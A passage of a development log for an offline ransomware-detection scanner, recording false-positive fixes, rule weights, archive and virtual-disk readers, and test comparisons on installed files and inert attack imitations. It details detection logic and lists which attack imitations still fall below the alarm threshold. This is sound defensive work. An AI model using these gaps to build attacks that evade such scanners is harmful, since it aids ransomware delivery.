| never used before | 6,342 | 6,213 | 110 | 13 | 4 | 2 | 19 (0.30 %) |

Three of the 19 hold an attack or the text of one: two logs of this project's own tests, whose names spell
out imitated attacks, and an archive that was made to write outside its folder (`invalid.tar` of tar-fs).
16 are false alarms:

- six icons of OneDrive and HP, `svg_active_content` 40: a `foreignObject` that Adobe Illustrator or a
  blur effect left behind, without a script; and one test picture of live-server, which has a script;
- Apple's `EnterFullscreen.pdf` (QTKit), `encrypted_content` 70: CR-62 does not cover every such picture;
- two more logs of the tests, `Bitcoin_Address_With_Payment_Context` 40: the rule takes the 40 hexadecimal
  digits of a Git commit for a payment address, next to its own name in the message of a failed test;
- botocore's description of Amazon RDS (`service-2.json.gz`), a YARA rule, 65;
- five archives with a program in them (`archive_executable` 35): PyCharm, Anghami, Homebrew's
  `test.dmg.gz` and two test packages of thread-stream.

This says nothing about missed attacks: only imitations were used for those. No real ransomware was tried.
Once these files are used to correct something, the next measurement needs new ones.

### CR-64 to CR-67 (2026-12-26): ordinary files

Baseline `e46ae74` (same code as `cd0153f`). On macOS, Python 3.14, local layers only.
The earlier lists were lost. This is the replacement set of 7,681 paths, including 52
selected for having had an alarm, and 866 inert cases. Medium starts at 25 here.
This is a comparison on development data, not a detection rate. The default external
alert threshold is higher.

| Finding | Reproduction before the change | Check with the correction |
|---|---|---|
| CR-64 | 22 SVG icons at 40, one PDF at 70 | The 22 decorations and the PDF score 0. Active content still counts. The PDF had a complete small ICC profile with 43 extra, repeating bytes and an incorrect checksum. Only a bounded periodic tail (up to 64 bytes) extends CR-62. Random and oversized tails still fail. |
| CR-65 | Two logs, two data files, a protection list and a donation page at 40. Five compressed reference descriptions at 65. | All 11 score 0. A checksummed address and payment context must coincide. A large reference must have the victim, encryption, demand and urgency near one another. The backup receipt imitation falls from 40 to 0. |
| CR-66 | A managed library at 65 and a JavaScript bundle at 100 | 0 and 20. The latter still contains download vocabulary. A pattern listing names is not a pipeline. Separate options and conversion calls do not establish a download. |
| CR-67 | Four archives at 35 and one at 50 | Four at 0 and one at 15. Only the member explained by the bundle layout, module import/export, shell completions or an extracted empty placeholder gets the exception. A prompt-like string still contributes 15. |

The Bitcoin rule requests local validation through its metadata. The scanner checks
[Base58Check](https://developer.bitcoin.org/reference/transactions.html),
[Bech32](https://bips.dev/173/) and [Bech32m](https://bips.dev/350/) including wide text.
The YARA file on its own only checks the spelling. A pack without this opt-in keeps
its own behaviour. Beyond 2,048 address candidates or 128 payment occurrences per
pattern, bounded checks retain the possible alarm. An incorrect payment address or a
long, fragmented demand can lose one clue. Other rules still apply. Package structure
is supporting evidence, not proof of origin. All member scans and the weights remain.

Tests reproduced the old results first. Two extra checks caught a fractional payment
and a pipeline with another command after it. A conflicting-name test caught evidence
shared between separate members. Counting real archive paths fixed that without
confusing macOS metadata companions with duplicates. After these corrections,
`python -m pytest -q` on test_images_svg, test_partial_encryption, test_yara_rule_coverage,
test_false_positive_fixes, test_software_packages, test_benchmark_fixes, test_script_precheck,
test_scripts and test_script_commands passed 903 tests.

Initial item 1 code `4105e9a`, no different outcomes on repetition. The offline comparison
used `fp_fast.py` with the saved list, `run_probe.py` in the four original groups,
`fp_diff.py`, `compare.py` and a row-by-row comparison including reasons, status and rule
names (ignoring elapsed time). Of 7,681 paths, 41 fell, none rose and one test log
kept its 100 with a lower contribution from the rules. Clean 7,375 to 7,414, Low 247 to
249, Medium 37 to 5, High 19 to 11 and Critical 3 to 2. The remaining 18 are ten browser
reinstallation scripts that download and run software, an active SVG, two logs with
attack text, a traversal test archive, two single-program archives and two disk-image
cases. The latter four lack sufficient evidence to distinguish safe distribution from
delivery of a program. One listed script from the earlier exam was no longer present.
No imitated attack lost an alarm (480 of 539 before and after). Three of 327 ordinary
imitations still alarm, down from four. The double extension, shortcut to an installer
and package with settings and a manual remain ambiguous under CR-41 and CR-56.

The first safe suite on `70fb7bf` caught a new slow regular expression, `_DIV_ATTR`.
Searching repeated whitespace took up to 4.11 seconds in the guard. Anchoring the
attribute reader to the start of each remaining slice brought all 128 guard shapes
for this pattern under one millisecond locally. The input slice remains bounded.

#### Follow-up to CR-64 through CR-67 (2026-12-26)

`suite.py 5` at `468fabf` passed 5,918 tests with 60 skipped and 4 deselected.
The previously failing SVG check passed. Rereading the 622 SVGs produced no
result changes. This run predates the independent review cases.

The separate `run_probe.py OUT.json cases_review` run used the scanner in each
checkout. The 16 inert cases produced 16 alarms at `cd0153f` but only nine at
`468fabf` and `f8ae3a6`. Two scripts with comments, two with empty companions,
two backup demands and a separated hidden download lost their alarms. A second
download retained its alarm but fell from 100 to 65. The four previous groups
had not covered these boundaries. New red tests reproduced these problems
and checked quotes, block comments, placeholder metadata, contact after a receipt,
wide text and changes to each bundle component.

- CR-65 now recognises only a self-service backup account receipt with a recovery
  key. Demands, contact and instructions to restore the files still count.
- CR-66 recognises an explicit hidden launch and a download across a script even
  when separated. The separate encoded-option and regular-expression cases stay
  below the alarm threshold.
- CR-67 removed the exception for shell completion names. An actually empty
  script cannot start. Standalone CommonJS evidence requires the whole small
  file to consist of a strict prologue, an import, a declaration and its export.
  A supported thin Mach-O package requires matching SHA-256 hashes for each code
  page and both metadata files. See Apple's [slot definitions](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/kern/cs_blobs.h).
  This is internal consistency only. Publisher identity and trust are unverified.
  No member is exempted from its content scan.

At `4365e5d` all 16 review scores matched `cd0153f` again. The comparison uses
Medium or higher (25 points), so 35 and 40 are alarms even though below High.
The package, false positive and rule group passed 218 tests. A separate 20,000-space
check on the first draft of the module recogniser took 5.54 seconds. Removing the
ambiguous split around an optional semicolon brought it below a millisecond before
commit. Strict mypy reported one new untyped return. The offset annotation and
two assertions on the nested scan result at `98f431e` passed 151 package and action
tests. No execution logic changed in that last step.

An annotation alone did not fix the strict return diagnostic. The concrete
integer conversion at `6779d38` removed it. The full read of 7,681 files and
four original groups at `4365e5d` matched `f8ae3a6` row by row, ignoring elapsed
time. None of the 41 ordinary alarms returned. The totals with the Windows
checkpoint included were 18 ordinary alarms, 493 of 539 attack imitations and
3 of 327 benign imitations. These sets are development checks.

Verification on `0f0f823` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 621. The five parts of `suite.py 5` passed
(6,015 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-68. Windows action descriptors and spreadsheets (2026-12-26)

The red phase reproduced 35 failures before the reader and selection changes.
Two further failures exposed archive priority and a shell script under a table
extension. The initial Windows, file selection, archive priority, limits, scripts
and GUI group passed 214 tests. The action fields are read without handing the
file to Windows, launching commands, computing a formula, or visiting a reference.
Unreadable XML or a cut inspection is reported as incomplete. Default folder
scans add ten types and preserve independently customised lists. The existing
Internet shortcut check now also covers remote working directories.

At `f8ae3a6`, the single early checkpoint, the four original groups gained 13 alarms.
Two library files, a shortcut, a remote shell icon, a web query and a library inside
a ZIP moved from Clean to Medium. A settings link, a spreadsheet formula, a redirected
RemoteApp, a sign-in command, a scriptlet, a privileged Java application and a remote
installer moved from Clean to High. Newly selected ordinary examples in six formats
kept their scores. No original attack imitation lost an alarm.

The ordinary list had a single change. One already flagged installer ISO contained
two RunOnce entries. Their expanded strings requested a local upgrader at logon.
The draft had given them the same weight as an explicit command (35 to 95 on the ISO).
New failing cases covered a local program, binary or deleted values, punctuation in
a value name, broken strings and lookalike settings keys. The follow-up uses the
existing persistence weight (25) for an ordinary startup entry and 60 for commands
or remote launches. Only string values in startup keys count. References:
[Run keys](https://learn.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys)
and [registry types](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-value-types).

The focused run passed 228 tests with `python -m pytest -q` on the six files
`test_windows_actions`, `test_file_selection`, `test_archive_member_priority`,
`test_archive_limits`, `test_scripts` and `test_gui_overview`. These are static
checks. The field combinations neither establish intent nor confirm execution.

Verification on `dc0933c` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 621. The five parts of `suite.py 5` passed
(6,029 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

The repeat at `1c3ca5e` changed just that ISO from 95 to 60 (35 for the program,
25 for the startup request). The original 7,681 paths kept their 18 alarms.
The four groups were unchanged from the checkpoint at 493 of 539 and 3 of 327.
All 16 review cases retained the original scores.

The original list contained no plain text files. A supplementary draw from
installed software used a separate seed and at most 240 files per type, excluding
the earlier list by path and digest. Of 284 files (240 text, 27 registry, 17 CSV),
none alarmed at `468fabf`. At `1c3ca5e`, two registry files reached Medium (25).
Both really register a local updater for a single logon. Treat these as two
ordinary alarms. Each file contains just the startup key. Its location and
command text cannot establish the trustworthiness of the eventual program.
No exception by name or extension was added. These files are development data.

#### CR-69 and CR-70. Web delivery, text notes and read status (2026-12-26)

The initial web and note group failed 27 tests. A separate failure showed
that requiring a literal POST would lose an existing password-send signal.
The revised logic keeps that evidence for external and dynamic requests.
It promotes an external POST of the named password form, with separate cases
for another form and local requests. The ClickFix rule requires a copy action,
download evidence and instructions for a run dialog, Terminal or file manager.
An atob redirect reports only the destination origin. Literal Uint8Array bytes
share the existing payload limits, deduplication and recursive scans. Automatic
saving of decoded content under a risky name is a separate clue and does not
invent a payload or establish execution.

Text files join the default folder selection. A local window must contain a
claim and a demand. The scanner reads up to 1 MiB and marks omissions. An
existing ransom-note rule is not scored twice. Text is neither treated as
script code nor forwarded by the new reader. The original byte-ratio test
reported ordinary accented UTF-8 and BOM-marked UTF-16 text as unsupported,
even for recognised notes and Windows actions. Six extra tests reproduced
the status problem on ordinary text and descriptors. The fallback requires
a strict decode, letters and printable characters, and preserves unsupported
status on binary fragments. The focused web, rules, notes, signals, Windows
actions, selection, scripts, integrity, partial encryption and recovery group
passed 489 tests.

In the supplementary set, 11 text files went from unsupported to complete
with unchanged scores. Neither of the two registry alarms changed. The
original probes gained 12 alarms (493 to 505). Six web cases rose, of which
one password form already alarmed. Seven text notes rose from Clean to High.
The three benign text probes entered folder scans without an alarm.

The complete comparison at `ae14eb7` left all 7,681 ordinary scores unchanged.
The 16 status-only changes were 15 Unicode JavaScript files and one archive
containing text, now complete. All four original groups agreed with the
focused results (505 of 539 and 3 of 327). The 16 review scores stayed the same.
The four note files in that group are now selected in default folder scans.

#### CR-71. Destructive use of ordinary encryption tools (2026-12-26)

Six static combinations failed to alarm before the change. Twelve ordinary
controls passed. The command table checks a password archive with source
removal in one invocation, or nearby removal of volume protectors followed by
encryption. Ordinary provisioning and protected backups alone did not trigger
the category. The command, script and mapping group passed 59 tests. In the
first probe group, two volume-encryption fragments and one archive fragment
rose from 0 to 70, with no other score change. Full comparison pending.
See [volume encryption](https://learn.microsoft.com/en-us/windows/win32/secprov/win32-encryptablevolume).

The safe suite at `93edae8` failed three tests. Default text selection
included the worker test's own counter and the integration test's note.
The counter now uses a non-selected suffix and the integration check
requires both the note and its impact count. A helpdesk warning genuinely
alarmed. A payment word alone no longer counts as a recovery portal. All
69 tests in the affected focused groups passed after these changes.

At `fdde621` the entire 7,681-file comparison against the item 3 snapshot
showed no changes. The 284 extra files retained the two startup alarms.
All four groups changed only the three encryption cases (505 to 508 of
539 inert attack cases, 3 of 327 ordinary imitations unchanged). The
separate 16-case review retained all 16 scores and alarms.

Verification on `fdde621` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 621. The five parts of `suite.py 5` passed
(6,102 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-72. A single local RunOnce request (2026-12-26)

The initial regression group failed 13 tests and passed 100. Separating
co-delivery and reset checks and adding more controls gave 14 failures
and 141 passes before changing the reader. The first implementation failed
four mixed valid and unreadable cases and 11 more cases with a second code
reference. The corrected RunOnce, descriptor, script, indicator registry,
mapping and archive extractor group passed 360 tests. The examples are
data only. No registry entry was imported or target started.

Version `2026.12.26-5` leaves `persistence` at 25. One unambiguous local
executable in one RunOnce value has a separate visible contribution of 10.
Commands, remote references and stronger evidence still take priority.
The archive check compares executable basenames across the listing,
including nested members, before scanning the first member. It keeps
the stronger signal on incomplete inventories. The reader handles quoted
strings and UTF-16 hex(1) and hex(2) values without expansion. A malformed
value now keeps the evidence of other values and marks the scan partial.

The two ordinary loose imports scored 0 before CR-68, then 25, now 10 each.
The image scored 35 before CR-68, then 60 after the initial correction,
now 45 (35 archive + 10 member). The ISO, Joliet and Rock Ridge listings
each contained 25 files, no matching program, no nested archive and no
unreadable or skipped members. There was no UDF tree. All 25 members were
scanned. The result remains partial because another member hit the
200,000-character prompt inspection limit. A temporary folder provides no
assurance. A local program could be planted or replaced before sign-in.
See [the threat model](THREAT_MODEL.md) for residual risks.

At `e8976f9`, the original four `run_probe.py` groups and a separate
`run_probe.py OUT.json cases_review` run from the checkout matched the
pre-change results field by field except elapsed time. No attack imitation
lost an alarm. A second in-memory comparison covered all 32 recognised
command names, two root keys, Run and RunOnce, three spellings including
quoted full paths and three value encodings. All 1,152 cases retained their
command signal. No startup command was run.

| Development set | Before CR-72 | After | Changed scores |
|---|---:|---:|---|
| 7,681 ordinary paths | 18 alarms | 18 | One image, 60 to 45 |
| 284 extra paths | 2 alarms | 0 | Two imports, 25 to 10 each |
| 539 inert attack imitations | 508 alarms | 508 | None |
| 327 ordinary imitations | 3 alarms | 3 | None |
| 16 independent review cases | 16 alarms | 16 | None |

The comparison used `fp_fast.py` for the original list and the same offline
scanner for the extra paths. We reviewed all three differences. The earlier
41 ordinary alarms stayed below 25. The comparison uses installed software
and harmless examples, with known cases included deliberately.

Four ZIP files and four other registry files had newer modification times
between runs. We rescanned the current bytes on both revisions, verifying
identical digests across the paired runs. All eight matched the comparison,
including seven unchanged unsupported statuses. The older bytes are not
available for a separate comparison. In a separate directory test with one
worker and caching on, two scans each scored 10 for the loose import, 45
for the archive with an unrelated file and 60 for the archive carrying
the named program. The program was a text placeholder.

Verification on `e8976f9` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 621. The five parts of `suite.py 5` passed
(6,275 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-73. Compressed streams and ZIP packages (2026-12-26)

The initial archive tests had 23 failures in 24 cases. Extending the
controls gave 30 failures in 48, including other formats tracked separately
below. Four Java checks failed after adding ZIP traversal alone. A separate
test exposed a second end-of-stream read reporting invalid padding when
padding crossed the input buffer. The reader now remembers the end until
rewound. The focused archive, file selection, descriptor and text group
passed 395 tests with one skip and one intentional duplicate-name warning.

The ten additional folder extensions use the current archive budgets.
XZ also limits decoder memory to 96 MiB for each section. Tests cover
concatenated streams, incomplete data, excessive expansion, seek and a
second read after the end. Java entry-point evidence requires the main
manifest section and a matching class with the class-file signature.
Windows ZIP packages and bundles use the same member pipeline. These tests
did not execute bytecode or install an application. See the [XZ reader
interface](https://docs.python.org/3/library/lzma.html#lzma.LZMADecompressor)
and [JAR specification](https://docs.oracle.com/en/java/javase/21/docs/specs/jar/jar.html).

The run on `bff6c3c` matched the CR-72 snapshot across all 7,681 ordinary
and 284 extra paths and all 16 review cases. Every difference in the four
original groups was reviewed. Both compressed tar lures went from 0 to 95,
two single compressed executables from 0 to 35, the Java package from 0
to 35 and the Windows package from 0 to 100. Java bytecode itself remains
unsupported. Two ordinary ZIPs containing Java libraries changed from
partial to complete with no score change. Totals were 514 of 539 and 3 of
327 at Medium or above. No imitation lost an alarm.

Verification on `bff6c3c` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 621. The five parts of `suite.py 5` passed
(6,318 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-74. Legacy archives and UDF (2026-12-26)

Before the changes, ten initial legacy checks failed, then seven more ACE,
path and budget checks and two listing checks failed. The UDF group failed
three cases with one control passing. Harmless fixtures include a bridge
disc with different names in its two trees and a separate UDF-only image.
No disc was mounted. The combined archive, image, package and selection
group passed 434 tests, with three skipped and one duplicate-name warning.

For CAB, ARJ and UDF-only images, the reader requests the specific decoder
from the trusted local 7-Zip command. Listing is capped at 4 MiB and 10,000
records. Member data goes to a pipe with a deadline and is checked against
both the listed size and the archive budget. No member is executed and no
volume names are followed. A missing decoder or unreadable listing leaves
a partial result. ISO bridges use the original ISO tree and the UDF tree.
A separate ACE reader validates header checksums and streams stored members
with data checksums. The installed 7-Zip did not offer ACE. Another local
reader recognised a synthetic ACE header but returned an empty directory.
Compressed, split and encrypted ACE data therefore remain explicitly
uninspected. The two stored-width fixtures are synthetic, without external
interoperability validation. No software was installed.

Format references include [MS-CAB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cab/),
[ARJ headers](https://www.fileformat.info/format/arj/corion.htm) and
[ACE header descriptions](https://binref.github.io/lib/thirdparty/acefile.html).

The repeat on `9ed02fb` changed no scores or ordinary-file results (7,681
and 284 paths). Of the 866 original and 16 review cases, only three invalid
archive markers changed. The new types entered folder scans and reported
partial inspection instead of unsupported. These fragments contain no
valid directory. They remain below Medium. Counts are 514 of 539, 3 of 327
and 16 of 16, with no lost imitation alarm.

Verification on `9ed02fb` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,343 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-75. Standalone virtual disks (2026-12-26)

The first 18 tests in `tests/test_virtual_disks.py` had 17 failures.
Separate red tests covered a GPT partition, a VHDX payload overlapping
its log, reused VHD blocks and inconsistent VHD footer copies. Running
`python -m pytest -q` on that module, file selection, extra archives,
legacy archives, UDF images and archive limits then passed 162 tests.

A private, size-limited logical copy can now supply FAT or NTFS bytes
to a local 7-Zip decoder. The virtual disk itself never goes to a driver
or a command. Reads cover standalone fixed and dynamic VHD data and
standalone VHDX with 512-byte logical sectors. Partition handling covers
an unpartitioned volume, primary MBR partitions and a bounded primary GPT
with both header and entry checksums. Unknown layouts, missing support,
conflicting metadata, parent references, dirty logs and logical sizes
above the remaining archive budget leave gaps in the result. Folder
selection migrates old defaults and preserves custom lists.

The fixtures used generated FAT12 with one inert text member. Independent
typed 7-Zip listings reported 1,474,560 logical bytes for the three
unpartitioned fixtures and the expected member in the FAT image.
No real NTFS tree, attached image or Windows installation was used.
See the [VHD description](https://learn.microsoft.com/en-us/windows/win32/vstor/about-vhd),
[MS-VHDX](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-vhdx/89270f3c-94c9-4363-a678-92b1ca7990a0)
and [UEFI GPT format](https://uefi.org/specs/UEFI/2.10/05_GUID_Partition_Table_Format.html).

At `4ec058e` both lists matched the previous revision across all 7,681
and 284 paths. No change in the 16 review cases. Two original probes
changed coverage only. The VHD marker went from complete to partial and
the VHDX marker from unsupported to partial. Both entered folder scans.
Neither is a disk with a readable filesystem. The alarms stayed at
514 of 539 and 3 of 327. There was no lost imitation alarm.

Verification on `4ec058e` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,369 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-76. Document links to a program or archive (2026-12-26)

The first run of `tests/test_document_links.py` failed 23 of 50 checks.
One hex-string test generated an invalid annotation. The corrected test
failed on the previous code and passed on the new code. Later red cases
covered the display limit cutting through a URL, nested workbooks, Word
and RTF fields, additional program types, XML references and a formula
after the initial read. The first wider run failed one existing check
because a complete sheet without any formula entered command inspection.
The reader now skips that sheet and checks later rows if only a prefix
has been read. The final focused `python -m pytest -q` run passed 242
tests across document links, document objects, Office relationships,
document commands, the pattern guard, partial evidence and Office types.

A PDF URI action, an external OOXML hyperlink, a Word or RTF field or
a literal worksheet HYPERLINK target now scores 35 once per document
if it names a runnable file or archive over HTTP(S) at an IPv4 or IPv6
address. A field and a relationship for the same link do not double the
score. The added evidence stores no raw URL. The URL path is checked
separately from the query and fragment. Printed text, an ordinary IP
page or a domain alone are insufficient. Stronger action, template and
network-share evidence remains separate. Registry version `2026.12.26-6`.

The reader does not evaluate formulas, follow redirects or contact a host.
The target can be legitimate. Named domains, computed paths, links longer
than 8,192 characters and actions outside the existing document walk are
not covered by this signal. The worksheet test follows the
[HYPERLINK argument order](https://support.microsoft.com/en-us/excel/work-with-links-in-excel).

The offline repeat at `540e9d9` matched CR-75 on all 7,681 and 284
ordinary paths. One probe changed. A PDF annotation pointing to a ZIP
at a numeric host went from 0 to 35. The four original groups now have
515 of 539 attack imitations and three of 327 ordinary imitations at
25 or above. No attack imitation lost points against `e46ae74`. All
16 independent scores in `cases_review` match the pre-change baseline.

Across CR-64 to CR-76, the comparison with `e46ae74` found 59 changes
on the original list. Of these, 41 dropped below 25, 15 scripts and one
ZIP gained complete status, a test log held at 100 with a lower rule
contribution and one ISO moved from 35 to 45. No new path crossed 25.
The remaining 18 and the three ordinary probe alarms are described under
CR-64 to CR-67. The 284 additional paths still have no alarms.

Of the 24 labelled attack examples below 25, five are invalid archive
or disk fragments with partial results. One document has a named-domain
sign-in link without other evidence. Six scripts download without starting
the file, one toggles the backup setting alone and one contains a loader
with placeholder data. Seven are shortcut cases and three are ambiguous
packages without enough independent static evidence. These limits remain
visible in the count. The labels and threshold here describe this offline
comparison only.

Two passes through an isolated worker with its cache enabled gave the
same six results each time. The PDF and DOCX direct archive links scored
35, while equivalent named-domain links and numeric-host ordinary pages
scored 0. The CR-72 warm-worker repeat also held at 10 for the loose
import, 45 in the unrelated package and 60 with the matching program
placeholder. These checks used inert generated data.

Verification on `540e9d9` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,431 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### Item 4. First independent draw, frozen at `540e9d9` (2026-12-26)

Before looking at the results, a seeded draw (2026122676) selected
5,382 distinct non-empty files in 14 formats from 56,153 eligible installed
paths. The cap was 520 per extension and 20 MiB per file. System and
application trees only, excluding links, test fixtures, private data
locations and sample collections. Paths and content digests from all
three retained lists were excluded. This cannot establish disjointness
from the lost historical lists. A separate 30 inventory reports in eight
formats produced 240 new files after freezing the code. The two lists
had stable digests before and after both offline `fp_fast.py` passes.

| Set and revision | Clean | Low | Medium | High | Critical | Complete | Partial | Unsupported |
| --- | ---: | ---: | ---: | ---: | ---: | ---: | ---: | ---: |
| Installed, `e46ae74` | 5,363 | 14 | 4 | 1 | 0 | 4,687 | 594 | 101 |
| Installed, `540e9d9` | 5,281 | 91 | 9 | 1 | 0 | 4,811 | 383 | 188 |
| Generated, both | 240 | 0 | 0 | 0 | 0 | 240 | 0 | 0 |

Reviewed all 362 changed installed results by index, including evidence
and coverage. One PDF and two SVGs lost the colour-profile or inactive
content alarm. One JAR lost a payment-context alarm and retained a
10-point inspection limit. One existing gzip still carried a command
file and scored 35. Of the nine new JAR alarms, three had a declared
entry point with matching class bytes (one also had native programs),
two other archives contained native programs or shared libraries and
three carried actual scripts (shell, CommonJS and PowerShell). The last
included six JavaScript files with byte-identical gzip copies. Only the
copies generated the archive finding. A separate entry point was
present but excluded by general software packaging evidence.

The other changes were 33 scripts and 26 texts going from unsupported
to complete, one AppX and two bzip2 files now partial, and JARs affected
by inspection of their members. In 146 JARs a member lacked a reader,
66 became complete and 75 reached the member limit at 10 points. The
result counts are specific to this selection. Installed files are not
certified harmless. None of these files establish attack coverage.
This first draw is now development data and must not be reused as a
new independent exam.

#### CR-76 follow-up. OCR-independent fixtures (2026-12-27)

Two completed Ubuntu jobs (Python 3.12 and 3.14) in
[tests on `346f1f7`](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/52013807926)
failed the same seven PDF checks. The link score was 35. Every failure
expected complete inspection of a page without text when the status
was partial. The OCR integration test also skipped on both jobs.
Restricting the test process search path to exclude the OCR helpers on
the unchanged revision reproduced all seven failures, each reporting a
page-count failure. The page now includes visible text. A separate blank
page with OCR disabled must report the missing layer and keep the link
alarm. `pytest -q tests/test_document_links.py` passed all 63 tests twice,
with and without the external OCR tools. No production change. Both macOS
jobs had zero steps and runner acquisition failure annotations.

#### CR-77. Java entry points, disguised streams and review of nine alarms (2026-12-27)

The initial regressions failed nine cases. Five manifest or class pairs
lost to ordinary resources under byte or member limits. A duplicate
class name hid a matching header and generic software evidence hid a
declared launcher. The other failures involved a web asset delivered
twice and a ZIP using a stream suffix. Three direct stream recognition
checks also failed. Later focused tests caught mapped chunks, references
split across 64 KiB boundaries and marker-only comments or strings.

The JAR reader previews at most one unencrypted stored or deflated
manifest (64 KiB plus one byte, within the look-ahead and byte budgets)
only when selection is needed. Scripts and action files retain priority.
The declaration and matching class header must still be extracted from
the same archive. Duplicate declarations or classes, unsupported
compression, exhaustion of the budget and invalid bytecode remain limits.
A class header does not prove that the program would run. The scanner
does not interpret bytecode. A ZIP disguised as a compressed stream now
requires both a ZIP header and the ZIP directory check.

The Ubuntu 3.9 and 3.13, Windows 3.9 and 3.12 and coverage job logs
at `346f1f7` each showed the same seven PDF assertions as Ubuntu 3.12
and 3.14. Every affected job logged seven page-count failures in the
OCR fallback. All seven links reached Medium in each job. Coverage
reached 95.45% against the 93% gate. The two macOS jobs had no test
results because the hosted runners were never acquired.

**One focused review of all nine new alarms.** Each row refers to a
different archive in the frozen draw. None had internal JAR signature
files or signature blocks. This observation establishes neither origin
nor intent. Inspection was limited to package structure and static bytes.
No payload, interpreter, Java class or document handler was started.

| Draw index (zero-based) | Points | Evidence and decision |
| ---: | ---: | --- |
| 1666 | 35 | Six identical gzip copies of browser scripts, five source maps and a build descriptor. An author controls both copies and the metadata. Keep the alarm. |
| 1782 | 45 | Shell script with seven non-comment lines among 980 classes. The shell actions still apply outside that package. Keep the alarm and the limit. |
| 1813 | 35 | Three CommonJS modules, including process or file access. Import and export syntax cannot exclude executable top-level code. Keep the alarm. |
| 1846 | 35 | Declared launcher, matching class header, main name and argument descriptor. A service registration cannot explain away startup. Keep the alarm. |
| 1864 | 35 | Same launch evidence among 44 classes. The build descriptor gives no independent trust. Keep the alarm. |
| 1867 | 65 | PowerShell with process startup among 1,211 classes. Keep the program, script behaviour and member cap findings. |
| 1975 | 35 | Two Mach-O dynamic libraries, five ELF shared objects and one PE library. Library loading can execute code. Keep the alarm. |
| 2040 | 35 | Matched Java launcher, three PE programs and three PE libraries. The descriptor cannot separate their uses. Keep the alarm. |
| 2044 | 35 | Two native ELF files with entry addresses. Names without extensions and the surrounding classes provide no assurance. Keep the alarm. |

An experiment at `af513bd` reduced the web case to zero after comparing
the full bytes of both forms and requiring linked HTML, CSS, browser
context and zero-point scans for both scripts. Five stronger regression
tests failed, including the same layout with extra script code. The
experiment was removed. There is no new trust rule or score reduction
for web copies. A separate archive at index 1772 had a matching launcher
hidden by general software packaging. Its previous 10 points covered
only the member limit. The focused check now reports 45. This change
adds evidence without asserting harmful intent. The focused rerun passed
368 tests and skipped two. The earlier run including the hostile regex
shapes passed 360 and skipped two before the stronger assertions.

On `f9eccc7`, the isolated worker with caching enabled returned the
same four scores on both passes. The disguised ZIP scored 35, the JAR
with a late launcher 45, the same layout without matching class bytes
10 and the site with paired scripts 35. A separate two-pass check of
six PDF and DOCX links without external OCR programs kept the two
direct downloads at 35 and the four controls at zero, all complete.

On the retained comparison, `fp_fast.py` completed 7,681 paths in
192 seconds (7,665 distinct scan keys), with 7,414 Clean, 249 Low,
five Medium, 11 High and two Critical. The 284-file supplement kept
282 Clean and two Low. Comparing all recorded fields other than timing
with `540e9d9` found zero changed entries on both lists, the four probe
groups (176, 229, 244 and 217) and `run_probe.py OUT.json cases_review`
(16). At 25 points, the counts remain 515/539 attack imitations,
3/327 ordinary imitations and 16/16 review cases. The differences from
`e46ae74` are the same as for CR-76. None of the 20 additional synthetic
admin-rule fixtures changed scores, contributions or status in the
separate comparison with `e46ae74`. No example was started.

Verification on `f9eccc7` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,482 passed, 60 skipped, 4 deselected). The exclusions in the handoff
